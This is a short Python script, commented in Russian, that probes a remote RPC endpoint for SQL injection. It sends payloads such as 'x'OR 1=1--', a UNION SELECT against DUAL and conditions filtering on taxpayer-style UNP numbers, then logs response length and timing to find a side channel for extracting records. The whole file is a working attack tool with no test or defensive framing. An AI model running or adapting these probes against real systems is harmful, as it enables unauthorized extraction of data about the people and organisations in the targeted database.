"""Разведка формы ответа: есть ли в //OK данные строки и зависит ли длина от числа строк.

Если длина //OK зависит от числа совпавших строк — у нас есть счётный канал
(и, возможно, данные в теле ответа). Если нет — выгрузка остаётся слепой.
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import rows
from rpc import build_frame

PROBES = [
    ('все строки (1=1)', "x'OR 1=1--"),
    ('одна строка (UNP=)', "x'OR UNP='100682474'--"),
    ('диапазон УНП', "x'OR UNP BETWEEN '100682470' AND '100682479'--"),
    ('точный несуществующий', "x'OR UNP='999999999'--"),
    ('UNION SELECT', "x'OR 1=1 UNION SELECT 'MARKERX' FROM DUAL--"),
    ('подзапрос в условии', "x'OR (SELECT 'MARKERX' FROM DUAL)='MARKERX'--"),
]

for label, payload in PROBES:
    try:
        st, data, el = rows.post(build_frame(rows.FIO, payload), timeout=60)
        text = data.decode('utf8', 'replace')
        print('%-24s %3dB  %.2fs  %s' % (label, len(data), el, text[:150]))
    except Exception as e:
        print('%-24s ОШИБКА %s' % (label, e))
    sys.stdout.flush()
